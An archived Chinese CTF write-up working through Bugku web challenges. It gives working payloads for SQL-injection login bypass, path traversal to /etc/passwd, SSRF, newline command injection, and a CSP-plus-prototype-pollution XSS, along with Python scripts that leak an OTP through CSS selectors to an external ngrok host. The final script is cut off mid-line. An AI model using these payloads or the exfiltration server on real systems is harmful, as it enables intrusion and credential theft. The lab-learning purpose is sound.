---
title: Bugku 靶场 Web 练习
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/04/16/bugku-ba-chang-web-lian-xi
published_at: '2026-04-16'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: Bugku靶场web练习 看书之后动手实操了一下，持续更新。 inspect-m…
license: 版权归原作者所有
content_hash: sha256:1f2d50dc6b764efbaa21f2bce97123ac4efa1dbb1c450d27e10659d5eba90de8
---

> **原文标题**：Bugku 靶场 Web 练习
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/04/16/bugku-ba-chang-web-lian-xi>
> **发布日期**：2026-04-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年4月16日2026年4月16日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# Bugku靶场web练习

看书之后动手实操了一下，持续更新。

## inspect-me

直接F12

## my-first-sqli

已经知道查询语句，让登录语句恒定为真`' or 1=1--`或者`'or 1=1#`,此处#号和–号都是起到注释作用。

## post-the-get

直接抓包，将GET方法改为POST即可

## sqli-0x1

直接用`'or 1=1--'`回显:**why** **u** **bully** **me**

在首页查看源码发现注释:

访问/?pls_help得到：

```php
<?php
error_reporting(0);
error_log(0);

require_once("flag.php");

function is_trying_to_hak_me($str)
{
    $blacklist = ["' ", " '", '"', "`", " `", "` ", ">", "<"];
    if (strpos($str, "'") !== false) {
        if (!preg_match("/[0-9a-zA-Z]'[0-9a-zA-Z]/", $str)) {
            return true;
        }
    }
    foreach ($blacklist as $token) {
        if (strpos($str, $token) !== false) return true;
    }
    return false;
}

if (isset($_GET["pls_help"])) {
    highlight_file(__FILE__);
    exit;
}

if (isset($_POST["user"]) && isset($_POST["pass"]) && (!empty($_POST["user"])) && (!empty($_POST["pass"]))) {
    $user = $_POST["user"];
    $pass = $_POST["pass"];
    if (is_trying_to_hak_me($user)) {
        die("why u bully me");
    }

    $db = new SQLite3("/var/db.sqlite");
    $result = $db->query("SELECT * FROM users WHERE username='$user'");
    if ($result === false) die("pls dont break me");
    else $result = $result->fetchArray();

    if ($result) {
        $split = explode('$', $result["password"]);
        $password_hash = $split[0];
        $salt = $split[1];
        if ($password_hash === hash("sha256", $pass.$salt)) $logged_in = true;
        else $err = "Wrong password";
    }
    else $err = "No such user";
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>Hack.INI 9th - SQLi</title>
</head>
<body>
    <?php if (isset($logged_in) && $logged_in): ?>
    <p>Welcome back admin! Have a flag: <?=htmlspecialchars($flag);?><p>
    <?php else: ?>
    <form method="post">
        <input type="text" placeholder="Username" name="user" required>
        <input type="password" placeholder="Password" name="pass" required>
        <button type="submit">Login</button>
        <br><br>
        <?php if (isset($err)) echo $err; ?>
    </form>
    <?php endif; ?>
    <!-- <a href="/?pls_help">get some help</a> -->
</body>
</html>
```

可以看到过滤了：

```bash
'
 '
"
`
 `
<
>
```

来审计一下过滤函数，审计结果以注释的形式：

```bash
function is_trying_to_hak_me($str)
{
    $blacklist = ["' ", " '", '"', "`", " `", "` ", ">", "<"]; #定义过滤的字符
    if (strpos($str, "'") !== false) {
    #检测这里传入的str参数是否包含'，然后包含'，就会再次检测是否是字符'字符的形式，如a'b,是被允许的
        if (!preg_match("/[0-9a-zA-Z]'[0-9a-zA-Z]/", $str)) {
            return true;
        }
    }
    foreach ($blacklist as $token) { #挨个检测str里面的字符是否包含关键字符，进行过滤。
        if (strpos($str, $token) !== false) return true;
    }
    return false;
}
```

再看看之后的部分：

```php
if (isset($_POST["user"]) && isset($_POST["pass"]) && (!empty($_POST["user"])) && (!empty($_POST["pass"]))) { #user 和pass字段都不能为空
    $user = $_POST["user"];
    $pass = $_POST["pass"];
    if (is_trying_to_hak_me($user)) { #关键词检测
        die("why u bully me");#若出现关键词就过滤，返回why u bully me
    }

    $db = new SQLite3("/var/db.sqlite"); #打开数据库
    $result = $db->query("SELECT * FROM users WHERE username='$user'");#查询
    if ($result === false) die("pls dont break me");#查询语句出错则返回pls dont break me
    else $result = $result->fetchArray(); #

    if ($result) {
        $split = explode('$', $result["password"]); #以$符号为分割标志来分割$result["password"]里面的内容。
        $password_hash = $split[0];#截取以$符号分割的第一个结果
        $salt = $split[1];
        if ($password_hash === hash("sha256", $pass.$salt)) $logged_in = true;
        #直接加密传入的pass，然后与数据库拉取的用户hash密码进行比较
        else $err = "Wrong password";
    }
    else $err = "No such user";
}
```

审计完后，我们可以开始构造，思路就是再user字段同时传入我们自定义的密码的sha256加密的hash,但是语句是什么，以及为什么可以这样做？

在 SQL 注入中，`UNION SELECT` 可以构造一行新的查询结果，并将其并入当前语句的结果集中。即使原本的用户名查询不到记录，只要最终结果集中存在我们伪造的这一行，后端在调用 `fetchArray()` 时仍然可以取到该行数据，并继续执行后续的密码校验逻辑。

原代码中，查询到用户后会对 `password` 字段做如下处理：

```
$split = explode('$', $result["password"]);
$password_hash = $split[0];
$salt = $split[1];
if ($password_hash === hash("sha256", $pass.$salt)) $logged_in = true;
```

可以看出，数据库中的 `password` 字段格式并不是明文密码，而是：

```
hash$salt
```

其中：

- `$split[0]` 是密码哈希值
- `$split[1]` 是盐值(源码自定义的)

后端登录时，会将我们提交的 `pass` 与数据库中的 `salt` 拼接，再做一次 `sha256` 计算。如果结果与数据库中保存的 `hash` 相同，就会登录成功。

因此，利用思路就是：

1. 自己选定一个明文密码，例如 `tian`
2. 自己选定一个盐，例如 `zy`
3. 计算：

```
sha256("tianzy")
```

得到：

```
370447440e696531ad8b1c21858fa2f40ad7a28336ecc0ecfa8a76f455da6689
```

那么我们希望伪造出来的 `password` 字段就是：

```
370447440e696531ad8b1c21858fa2f40ad7a28336ecc0ecfa8a76f455da6689$zy
```

这样一来，当我们在登录界面的 `pass` 中输入 `tian` 时，后端会执行：

```
hash("sha256", "tian"."zy")
```

也就是计算：

```
sha256("tianzy")
```

计算结果恰好与我们伪造的 `password_hash` 一致，因此条件成立，`$logged_in` 被置为 `true`。

也就是说，这道题的关键不只是 SQL 注入本身，而是通过注入**伪造查询结果中的 `password` 字段**，让后端按照我们的预期完成哈希校验。

```bash
SELECT * FROM users WHERE username='不存在的值'
UNION
SELECT
```

所以最终payload:

```php
user=admin'union%09select%091,'370447440e696531ad8b1c21858fa2f40ad7a28336ecc0ecfa8a76f455da6689$zy'--&pass=tian
```

union select 1,…..

当中的1只是占位作用，%09是空格的url编码。–符号代表注释符号。

## baby lfi

存在**HINT :** use the `language parameter`:)

猜测language是接受文件地址的变量名，?language=/etc/passwd即可得到Flag

## baby lfi 2

**Rules**

- include some critical file `why not /etc/passwd`

---

**Challenge**

Please Select a language of your choice : en/fr

**HINT :** Approved Paths, there is a directory, I wont tell you what’s stocked in it ? ;)`languages`

和第一题一样，使用language来接受目录，不能直接访问/etc/passwd,或许可以试试路径穿越

仔细研究HINT：

已批准路径，有一个目录，但我不会告诉你里面存放了什么 ;)`languages`

按照提示来理解就是：如果程序的检查要求你必须带上 `languages`，那你就先把 `languages` 放进路径里，再从那里用 `../` 逃出去。

之所以要先写 `languages` 再做路径穿越，不是因为文件系统要求必须这样，而是因为程序大概率只允许“看起来在 approved 目录里的路径”，所以要先骗过它的检查，再靠 `../` 在实际解析时逃出该目录。

最后payload:

`?language=./languages/../../../../../etc/passwd`

## challenge-creator

开启容器之后，发现生成挑战会自动生成json数据，而且json数据是直接嵌入网页的

![image-20260408213324792](./images/02.webp)

意味着可以尝试跨站脚本攻击（XSS）,尝试最基本的

![image-20260408213647076](./images/03.webp)

可以看到标签被自动替换成为狗头表情了，所以识别到应该是存在内容保护系统,即内容安全策略（CSP）防护XSS攻击。

查看网页源码，发现`js`源码（）

```javascript
<!-- TODO: Remove this script -->
    <script nonce="5oA7MKcg28QQeFnW759n1w==">
      let challenge, jsonCodeOutput;

      challenge = JSON.parse(
        new URL(window.location.href).searchParams.get("challenge")
      );

      console.log("challenge:", challenge);

      jsonCodeOutput = {};
    </script>

    <script nonce="5oA7MKcg28QQeFnW759n1w==">
      challenge = {
        name: "Name",
        category: "web",
        value: 100,
        meta: {
          version: "0.1",
        },
      };
      jsonCodeOutput = {
        tag: "code",
        attributes: {
          class: "block overflow-x-scroll rounded language-json",
        },
        id: "json-code-output",
      };

      console.log("default challenge:", challenge);
    </script>

    <script nonce="5oA7MKcg28QQeFnW759n1w==">
      const sitekey = "6LcxsckfAAAAAIngUXzlw931eegdBWErvFBPZ_K4";

      function outputChallenge(chal) {
        const jsonOutput = document.getElementById("json-output");
        const shareChallenge = document.getElementById("share-challenge");
        const containerOutput = document.getElementById("container-output");
        const value = JSON.stringify(chal, undefined, 2);
        const el = document.createElement(jsonCodeOutput.tag);

        el.textContent = value;
        el.id = jsonCodeOutput.id;
        for (const [attribute, val] of Object.entries(
          jsonCodeOutput.attributes
        )) {
          el.setAttribute(attribute, val);
        }
        hljs.highlightElement(el);
        jsonOutput.appendChild(el);

        shareChallenge.value = value;

        containerOutput.classList.remove("hidden");
      }
# 上面的函数总体上是美化输出
      function parseChallenge() {
        let assignedVal,
          value,
          parsedChal = {},
          chal = null;

        try {
          chal =
            JSON.parse(
              new URL(window.location.href).searchParams.get("challenge")
            ) || null;
        } catch (err) {
          console.error("Error:", err);
        }

        if (chal === null) {
            #如果没有拿到合法 challenge，就把输出区域隐藏起来，并清空内容，然后结束这个函数
          const containerOutput = document.getElementById("container-output");
          const jsonOutput = document.getElementById("json-output");

          containerOutput.classList.add("hidden");
          jsonOutput.innerHTML = "";
          return;
        }

        for (const [key, defaultValue] of Object.entries(challenge)) {
          value = chal[key];
          console.log("key:", key);
          console.log("defaultValue:", defaultValue);
          console.log("value:", value);
          if (typeof defaultValue === "number") {
            value = parseInt(value);
          }
          assignedVal = value || defaultValue;
          if (
            typeof assignedVal === "object" &&
            typeof defaultValue === "object"
          ) {
            if (parsedChal[key] === undefined) {
              parsedChal[key] = {};
            }
            for (const [subKey, subDefaultValue] of Object.entries(
              defaultValue
            )) {
              let subValue =
                chal[key] !== undefined ? chal[key][subKey] : subDefaultValue;
              console.log("subkey:", subKey);
              console.log("subDefaultValue:", subDefaultValue);
              console.log("subValue:", subValue);
              parsedChal[key][subKey] = subValue;
            }
          } else {
            parsedChal[key] = assignedVal;
          }
        }

        console.log("parsedChal:", parsedChal);
        outputChallenge(parsedChal);
      }

      function submitChallenge(event) {
        event.preventDefault();
        const formData = new FormData(this);
        const query =
          "challenge=" +
          encodeURIComponent(JSON.stringify(Object.fromEntries(formData)));
        window.location.href = `${window.location.origin}/?${query}`;
      }

      function loadCaptcha() {
        grecaptcha.render("captcha-div", {
          sitekey: sitekey,
        });
      }

      function updateHeight(el) {
        el.style.height = "";
        el.style.height = el.scrollHeight + 3 + "px";
      }

      window.onload = () => {
        const challengeForm = document.getElementById("challenge-form");
        const shareChallenge = document.getElementById("share-challenge");

        challengeForm.onsubmit = submitChallenge;

        parseChallenge();

        updateHeight(shareChallenge);
        shareChallenge.oninput = (event) => {
          updateHeight(shareChallenge);
        };

        loadCaptcha();
      };
    </script>
  </body>
</html>
```

这一整串代码只是处理了来自用户输入的challenge数据，进行解析，然后再次输出，实际在审计过程中，我们输入的XSS（>）只是简单的被当作字符串并入网页，没有成为网页的一部分内容，所以这里没有触发XSS漏洞，更详细地说：页面加载后，从网址里读取 `challenge` 参数，把它解析成一个对象。

但是尝试

```javascript
<script
  src="https://www.google.com/recaptcha/api.js?render=explicit"
  async
  defer
  nonce="dMxRGT9cLv5aDdwKvNV4oQ=="
></script>

<title>
  Challenge: '</title><h1>ddddd</h1><title>'
</title>
```

到这里转化了一下思路，另一个有趣的部分是这一部分代码中易受原型污染攻击的函数： `parseChallenge()`，`parsedChal[key][subKey] = subValue;`

原型污染是一种漏洞，攻击者可以改变对象的属性。一个典型的对象会从继承属性，因为几乎所有 JavaScript 对象都是 Object 的实例： `Object.prototype`

所以接下来的思路就是污染原型链`Object.prototype` ，就是直接修改`Object.prototype` 的属性，让每一个对象都继承`Object.prototype` 的新添加属性，这样，可以利用js源码中创建标签的代码来执行XSS攻击（也就是插入我们的恶意代码到`Object.prototype` 的属性当中，让其他对象继承，映射在网页上。）

但是有个问题，在：

```bash
 <script nonce="5oA7MKcg28QQeFnW759n1w==">
      let challenge, jsonCodeOutput;

      challenge = JSON.parse(
        new URL(window.location.href).searchParams.get("challenge")
      );

      console.log("challenge:", challenge);

      jsonCodeOutput = {};
    </script>
```

这一串是解析我们自定义的json数据，jsonCodeOutput被设置为空，但是很快在下一部分变量`challenge`会被覆盖，即：

```js
 <script nonce="5oA7MKcg28QQeFnW759n1w==">
      challenge = {
        name: "Name",
        category: "web",
        value: 100,
        meta: {
          version: "0.1",
        },
      };
      jsonCodeOutput = {
        tag: "code",
        attributes: {
          class: "block overflow-x-scroll rounded language-json",
        },
        id: "json-code-output",
      };

      console.log("default challenge:", challenge);
    </script>
```

这里设置的默认模板覆盖了我们自己传入的参数，即challenge变量里面的对象直接被覆成预设值。所以我们要想办法让浏览器跳过这个部分的代码执行，这样我们就能修改原型链的属性，给XSS乘胜之机。

所以，我们要修改CSP安全策略，这是一个修改的例子：

```javascript
</title><meta http-equiv="Content-Security-Policy" content="script-src 'self' 'unsafe-eval' 'strict-dynamic'"><title>
```

通过注入这个 payload，我们在浏览器控制台中注意到各种与 CSP 相关的错误，这表明我们的策略被正确处理：

![image-20260409160745180](./images/04.webp)

从控制台当中我们也看到了暴露出这三段js的哈希值

其中strict-dynamic的效果是

1. 只信任来自已经通过其他策略验证的脚本加载器（trusted script loaders）的脚本。这些脚本加载器是通过指定其他 CSP 指令（如 `self`、`unsafe-inline`、哈希值等）来明确允许加载和执行脚本的来源。
2. 所有其他来源的动态脚本（例如通过 `document.createElement('script')` 动态创建的脚本）将被阻止执行，即使它们在其他策略规则下是被允许的。

即,我们只需要在csp中加上第一段和第三段的哈希值，就可使第二段不被执行，因为只有这两段通过了我们自己制定的csp策略，而这两段的哈希在上面就已经暴露了，所以加入后的payload如下:

```bash
<meta
  http-equiv="Content-Security-Policy"
  content="script-src * sha256-eyVKju/vSji+klXiXwhgD7spFJI0/Kk10K2eq4a9NCU=' 'sha256-8+tX0RdD8rNbWDDLNb3z8ixoi28g7G5On2AwCBePR0Y=' "
/>
```

我们最后利用来污染原型链的函数是：

```javascript
 function outputChallenge(chal) {
        const jsonOutput = document.getElementById("json-output");
        const shareChallenge = document.getElementById("share-challenge");
        const containerOutput = document.getElementById("container-output");
        const value = JSON.stringify(chal, undefined, 2);
        const el = document.createElement(jsonCodeOutput.tag);

        el.textContent = value;
        el.id = jsonCodeOutput.id;
        for (const [attribute, val] of Object.entries(
          jsonCodeOutput.attributes
        )) {
          el.setAttribute(attribute, val);
        }
        hljs.highlightElement(el);
        jsonOutput.appendChild(el);

        shareChallenge.value = value;

        containerOutput.classList.remove("hidden");
      }
```

为什么呢？

正常情况下，前面的第二段脚本会把 `jsonCodeOutput` 设成：

```
jsonCodeOutput = {
  tag: "code",
  attributes: {
    class: "block overflow-x-scroll rounded language-json",
  },
  id: "json-code-output",
};
```

所以正常执行时，这个函数其实是在做：

创建一个 `<code>` 元素

```
const el = document.createElement("code");
```

把 JSON 文本放进去

```
el.textContent = value;
```

给它加 id

```
el.id = "json-code-output";
```

给它加 class

```
el.setAttribute("class", "block overflow-x-scroll rounded language-json");
```

插入页面

```
jsonOutput.appendChild(el);
```

所以正常情况下，页面里生成的是：

```
<code id="json-code-output" class="block overflow-x-scroll rounded language-json">
  ...
```

这是安全的显示逻辑。

但是，由于我们调整了CSP，让第二部分脚本不能执行，导致`jsonOutput`一直都是空。所以，会触发往上，往原型链寻找属性，刚好我们污染了原型链（即我们给原型链添加了这两个属性），所以`jsonOutput`也有了这个属性。所以我们给原型链添加的恶意属性也就被映射到了网页上，达成了XSS攻击。

### 最后的paylaod

```bash
{
  "name": "</title> <meta http-equiv='Content-Security-Policy' content=\"script-src * 'sha256-eyVKju/vSji+klXiXwhgD7spFJI0/Kk10K2eq4a9NCU=' 'sha256-8+tX0RdD8rNbWDDLNb3z8ixoi28g7G5On2AwCBePR0Y=' \"><title>",
  "category": "adss",
  "value": "111",
  "__proto__": {
    "tag": "script",
    "attributes": {
      "src": "你的外部 JS 地址",
      "id": "tianzy"
    }
  }
}
```

注意，sha-256哈希值要根据实际来替换，这道题的环境已经坏了。

考察点：

本题综合考察了 title 场景下的 HTML 注入、CSP 注入与 hash 白名单理解、客户端原型链污染、DOM sink 分析，以及多漏洞链式构造 XSS 的能力。

## HEADache

直接拿dirsearch扫描了一下，没有结果，似乎这道题没有做的意义

## lfi

直接?language=/etc/passwd即可，很简单的文件包含。

## nextGen 1

抓包发现POST请求：

![image-20260409213639537](./images/05.webp)

POST的body是service=http://hr.dep.nextgen.org/overview，猜测就是有SSRF

![image-20260409213649274](./images/06.webp)

修改链接，利用file协议读取文件即可，考察简单的SSRF。

## nextGen 2

直接转换127.0.0.1为其他进制即可。

![image-20260409215331053](./images/07.webp)

## Whois

是一个查询域名信息的web应用，不带人后后缀，即直接/query.php即可读取源码：

```php
<?php

error_reporting(0);

$output = null;
$host_regex = "/^[0-9a-zA-Z][0-9a-zA-Z\.-]+$/";
$query_regex = "/^[0-9a-zA-Z\. ]+$/";

if (isset($_GET['query']) && isset($_GET['host']) &&
      is_string($_GET['query']) && is_string($_GET['host'])) {

  $query = $_GET['query'];
  $host = $_GET['host'];

  if ( !preg_match($host_regex, $host) || !preg_match($query_regex, $query) ) {
    $output = "Invalid query or whois host";
  } else {
    $output = shell_exec("/usr/bin/whois -h ${host} ${query}");
  }

}
else {
  highlight_file(__FILE__);
  exit;
}

?>

<!DOCTYPE html>
<html>
  <head>
    <title>Whois</title>
  </head>
  <body>
    <pre><?= htmlspecialchars($output) ?></pre>
  </body>
</html>
```

$output = shell_exec(“/usr/bin/whois -h ${host} ${query}”);这里出现危险函数，意味着可以进行攻击，控制输入的字符，想办法让shell_exec接触到。

可以在host后面加上换行符，这样命令就会被分成两个部分，%0a是换行符的url编码。

**GET** /query.php?**host**=**whois.verisign-grs.com%0a**&**query**=**ls**

![image-20260410083100636](./images/08.webp)

得到回显,然后尝试读取flag:

```bash
GET /query.php?host=whois.verisign-grs.com%0a&query=cat thisistheflagwithrandomstuffthatyouwontguessJUSTCATME
```

没有回显，于是考虑加入空格的另外形式`+`

**GET** /query.php?**host**=**whois.verisign-grs.com%0a**&**query**=**cat**+thisistheflagwithrandomstuffthatyouwontguessJUSTCATME

最后成功解题。

## adversal

打开网页提示：

```bash
The web app of interest generates one time passwords for users. It lives at /otp
The page can also display HTML for an advertisement, supplied by the '?ad=' query parameter
Our admin bot will visit the OTP page with an advertisement on the page supplied by you
You need to exfiltrate the OTP from the page. Note that the OTP is different every time the page is loaded.
Good luck!
```

所以，尝试?ad=alert(1)无果，证明这道题不是简单的反射形XSS，也不一定是XSS,而且抓包看到了安全策略组：

![image-20260410095612182](./images/09.webp)

```bash
Content-Security-Policy: script-src 'none'; #不允许外部脚本运行，禁止加载任何JavaScript脚本
object-src 'none';  #禁止加载任何插件内容 <object> <embed> <applet>
connect-src 'self'; #只允许内部或者同源的网址，只允许向同源网站发起请求（fetch xmlhttprequest websockt）
```

所以，这里我们无法简单地进行XSS攻击，CSP 似乎只允许样式表和图像。请注意，由于没有指定 `default-src` 指令，这些资源可以来自任何来源。

### 继续探索

1.每一次进入/otp产生的`Here is your one time password!`都不一样

2.Admin Bot部分

Supply your advertisement. The admin bot will visit /otp?ad=your_ad

随便输入字符会被跳转转到done.html，同时要求提交OTP,这是我们无法知晓的，同时页面显示提交正确的OTP就能获得Flag

### 整理思路

所以现在我们已经知道admin bot会访问/otp?ad=your_ad，只要我们能拿到admin bot 的`Here is your one time password!`就能完成解题。

所以我要想办法找到admin bot 的passwd，由于安全策略，我们只能通过在styless标签插入链接和图片链接注入帮助我们实现读取passwd。

给/otp传参，是可以嵌入网页作为属性来映射的，若访问/otp?ad=

查看网页源码，可以看到：

```bash
 <div class="column four wide">
        <div id="ad">
            <div style="display: inline-block;">
                <link rel="stylesheet" href="https://...ngrok.com/style/0">
            </div>
        </div>
```

链接已经成为网页的一部分。

### 构造攻击

具体的攻击流程是，服务器读取当中的链接，发送请求，我们在后端的链接里设置读取value的值，但是为什么可以这样做？

/opt 里面显示的passwd不是的标签不是内容，是储存在value里面的，就是：

```bash
input id="otp" name="otp" type="text" value="75KMZ3BufQuQ" disabled />
    </div>
```

我们仍然需要一个方法来实际从页面上读取 OTP。一个关键的观察是，OTP 存储在一个元素的 `value` 属性中，而不是其文本内容中。通过阅读关于 CSS 选择器（ https://www.w3schools.com/cssref/css_selectors.php）的信息，我们可以发现 CSS 实际上可以在某种程度上与元素属性进行交互。具体来说，你可以定义一个 CSS 规则，该规则仅当某个属性包含特定值时才将样式应用于元素。

感兴趣的伪类选择器是 `[attribute^=value]` ，它匹配所有属性值以 `value` 开头的元素。因此，我们只能对一个以特定字符串开头的元素应用样式。我们甚至可以使用多个这样的选择器来确定 OTP 的第一个字符。例如

```
input[value^="a"] {}
input[value^="b"] {}
...
input[value^="Z"] {}
```

只有其中一个选择器会实际匹配，具体取决于 `input` 的 `value` 属性的第一个字符是什么！那么我们该如何确定哪个选择器匹配呢？我们可以让每个规则为具有指向我们服务器的 URL 且 URL 中包含匹配字符的元素定义一个 `background-image` ！例如，我们可以构建 CSS

```
input[type="text"][value^="a"] { background-image: url("https://...ngrok.com/capture/a") }
input[type="text"][value^="b"] { background-image: url("https://...ngrok.com/capture/b") }
...
input[type="text"][value^="Z"] { background-image: url("https://...ngrok.com/capture/Z") }
```

加载图像时，浏览器会向包含首字符的相应 URL 发起请求。这使我们能够提取首字符。

如果我们直接在/otp?ad=加上下面的一长串，我们就能收到服务器发回来的值。

```javascript
<style>
input[type="text"][value^="a"] { background-image: url("https://...ngrok.com/capture/a") }
input[type="text"][value^="b"] { background-image: url("https://...ngrok.com/capture/b") }
input[type="text"][value^="c"] { background-image: url("https://...ngrok.com/capture/c") }
input[type="text"][value^="d"] { background-image: url("https://...ngrok.com/capture/d") }
input[type="text"][value^="e"] { background-image: url("https://...ngrok.com/capture/e") }
input[type="text"][value^="f"] { background-image: url("https://...ngrok.com/capture/f") }
input[type="text"][value^="g"] { background-image: url("https://...ngrok.com/capture/g") }
input[type="text"][value^="h"] { background-image: url("https://...ngrok.com/capture/h") }
input[type="text"][value^="i"] { background-image: url("https://...ngrok.com/capture/i") }
.....................
.....................
input[type="text"][value^="A"] { background-image: url("https://...ngrok.com/capture/A") }
input[type="text"][value^="B"] { background-image: url("https://...ngrok.com/capture/B") }
input[type="text"][value^="C"] { background-image: url("https://...ngrok.com/capture/C") }
input[type="text"][value^="D"] { background-image: url("https://...ngrok.com/capture/B") }
input[type="text"][value^="E"] { background-image: url("https://...ngrok.com/capture/D") }
input[type="text"][value^="F"] { background-image: url("https://...ngrok.com/capture/E") }
input[type="text"][value^="G"] { background-image: url("https://...ngrok.com/capture/F") }
input[type="text"][value^="H"] { background-image: url("https://...ngrok.com/capture/G") }
.................
</style>
```

但是只得到了第一个字符，但是，我们还想继续猜测下一个字符，那么现在就要依次获取其它值,可浏览器只会一次性加载所有css,导致我们无法一次性获得passwd，切所以我们需要换成从链接获取css的方法

```bash
<link rel="stylesheet" href="https://yourip/style/0">
<link rel="stylesheet" href="https://yourip/style/1">
...............
<link rel="stylesheet" href="https://yourip/style/10">
<link rel="stylesheet" href="https://yourip/style/11">
```

要攻击的服务器会先访问/style/0，加载我们猜测第一个字符的style的部分，得到第一个字符，之后服务器加载/style/1的style，这时我们带入第一个猜到的字符，(假设第一次猜测到的字符是b)即`input[value^="ba"] { background-image: url("https://...ngrok.com/capture/ba") }`然后继续猜测(从a-Z)，假设第二个字符是s,那么加载/style/2时，应该是：`input[value^="bsa"] { background-image: url("https://...ngrok.com/capture/bsa") }`

浏览器会同时加载前7个style/0 style/1 …/style/7,之后就在等待数据包,可我们的逻辑要等style/0里的capture触发之后,才会返回style/1的值幸运的是，http2.0支持多路复用，运行浏览器并发请求服务器，并接受以任意顺序返回。这就解决了只能发送7个包的问题。为了让浏览器接受http2.0必须使用https

使用https://ngrok.com/,他能提供免费的https和2.0

**之后我们写一个多线程脚本即可，建议自己手动写才能学习到东西，当然手动抄一边脚本，加深理解也可以。**

我这里提供参考脚本：

```python
rom flask import Flask, Response
import string
from threading import Condition, Thread
import requests
from pyngrok import ngrok

target_url = "http://49.232.142.230:11725"
passwd_num = 12
PORT = 8000 #flask监听端口

ngrok.set_auth_token("   ") #设置ngrok认证token，注意不要把token硬编码在代码里，最好从环境变量里读取
tunnel = ngrok.connect(PORT, 'http', bind_tls=True) #设置ngrok隧道

#创建flask app
app = Flask(__name__)

passwd_num = 12 #passwd长度

public_url = tunnel.public_url #获取公网地址
print(f"Public_URL: {public_url}")

class curr_stage:
    stage = 0
    data = ''

condition = Condition() #条件变量

#生成payload
def generate_payload():
    #<link rel="stylesheet" href="https://yourip/style/0">
    return ''.join(f'<link+rel="stylesheet"+href="{public_url}/style/{i}">'for i in range(passwd_num +1))

#生成每一条stylesheet
def make_style_line(c):
    #input[type="text"][value^="a"] { background-image: url("https://...ngrok.com/capture/a") }
    data = curr_stage.data
    return f'input[type="text"][value^="{data + c}"] {{ background-image: url("{public_url}/capture/{data +c}"); }}'
   # f'input[type="text"][value^="{data + c}"] {{ background-image: url("{ENDPOINT}/capture/{data + c}"); }}'

#生成stylesheet
def generate_stylesheet():
     charset = string.ascii_letters + string.digits
     return '\r\n'.join(map(make_style_line,charset))

#创建/capture/<data>路由
@app.route('/capture/<data>')
def capture(data):
    curr_stage.data = data
    curr_stage.stage += 1
    with condition:
        condition.notify_all()
    return ''

#创建/style/<stage>路由
@app.route('/style/<stage>')
def style(stage):
    with condition:
        condition.wait_for(lambda: curr_stage.stage == int(stage))

    return Response(generate_stylesheet(), mimetype='text/css')

# Flask服务器主函数
if __name__ == '__main__':
    payload = generate_payload()

    thread = Thread(target=lambda: app.run(port=PORT, debug=True, use_reloader=False))
    thread.daemon = True
    thread.start()

    session = requests.Session()
    session.get(f'{target_url}/visit?ad={payload}')

    res = session.get(f'{target_url}/flag?otp={curr_stage.data}')

    if 'wctf{' in res.text:
        print(res.text)
        exit(0)
    else:
        exit(1)
```

这是新手友好版本脚本,设置了很多debug的地方：

```python
from flask import Flask, Response
import string
import os
import time
from threading import Condition, Thread
import requests
from requests.exceptions import RequestException
from pyngrok import ngrok

# =========================
# 基本配置
# =========================

# 题目地址。这里用 rstrip("/") 去掉末尾的 /，避免后面再拼路径时出现双斜杠 //
target_url = "http://49.232.142.230:15435".rstrip("/")

# 目标密码/OTP 长度
passwd_num = 12

# 本地 Flask 监听端口
PORT = 8000

# 单次 HTTP 请求超时时间，避免程序无提示地一直卡住
HTTP_TIMEOUT = 15

# 等待远端把 12 位数据全部带回来的总超时
OVERALL_WAIT_TIMEOUT = 120

# /style/<stage> 路由内部等待当前阶段命中的最长时间
STYLE_WAIT_TIMEOUT = 120

# =========================
# ngrok 配置
# =========================

# 不要把 authtoken 硬编码进代码里。
# 你应该先在系统环境变量里设置 NGROK_AUTHTOKEN，然后在这里读取。

ngrok_token = "  "

ngrok.set_auth_token(ngrok_token)

# 创建 ngrok 隧道，把公网流量转发到本地 Flask 的 8000 端口
tunnel = ngrok.connect(PORT, "http", bind_tls=True)
public_url = tunnel.public_url

print(f"[DEBUG] Public URL: {public_url}", flush=True)

# =========================
# Flask app 和共享状态
# =========================

app = Flask(__name__)

# 用一个类来保存当前爆破进度
class curr_stage:
    # 当前进行到第几轮
    stage = 0
    # 当前已经拿到的前缀
    data = ""

# 条件变量，用来控制 /style/<stage> 按阶段顺序返回 CSS
condition = Condition()

# =========================
# 构造 payload
# =========================

def generate_payload():
    """
    生成注入到题目页面中的 payload。
    这个 payload 会一次性插入多张外链样式表：

        <link rel="stylesheet" href="https://你的公网地址/style/0">
        <link rel="stylesheet" href="https://你的公网地址/style/1">
        ...

    注意：
    1. 这里必须是 /style/，不是 /stly/
    2. 之所以 range(passwd_num + 1)，是为了把后续阶段的样式表也一并埋进去
    """
    payload = ''.join(
        f'<link+rel="stylesheet"+href="{public_url}/style/{i}">'
        for i in range(passwd_num + 1)
    )
    return payload

# =========================
# 生成 CSS
# =========================

def make_style_line(c):
    """
    生成单条 CSS 规则。

    例如当 curr_stage.data == "ab"，c == "c" 时，返回：
        input[type="text"][value^="abc"] {
            background-image: url("https://.../capture/abc");
        }

    浏览器一旦匹配到这一条规则，就会请求 /capture/abc，
    我们就知道当前前缀 abc 是正确的。
    """
    data = curr_stage.data
    prefix = data + c

    return (
        f'input[type="text"][value^="{prefix}"] '
        f'{{ background-image: url("{public_url}/capture/{prefix}"); }}'
    )

def generate_stylesheet():
    """
    生成完整样式表。
    每一轮都对大小写字母 + 数字做一次前缀匹配测试。
    """
    charset = string.ascii_letters + string.digits
    stylesheet = '\r\n'.join(map(make_style_line, charset))
    return stylesheet

# =========================
# Flask 路由：远端回连时会访问这里
# =========================

@app.route("/capture/<data>")
def capture(data):
    """
    当浏览器命中某条 CSS 规则时，会请求：
        /capture/<前缀>

    例如：
        /capture/a
        /capture/ab
        /capture/ab3

    这说明当前前缀是正确的，于是：
    1. 保存 data
    2. stage + 1，推进到下一轮
    3. notify_all() 唤醒等待中的 /style/<stage>
    """
    with condition:
        old_stage = curr_stage.stage
        old_data = curr_stage.data

        curr_stage.data = data
        curr_stage.stage += 1

        print(
            f"[DEBUG] /capture 命中: old_stage={old_stage}, new_stage={curr_stage.stage}, "
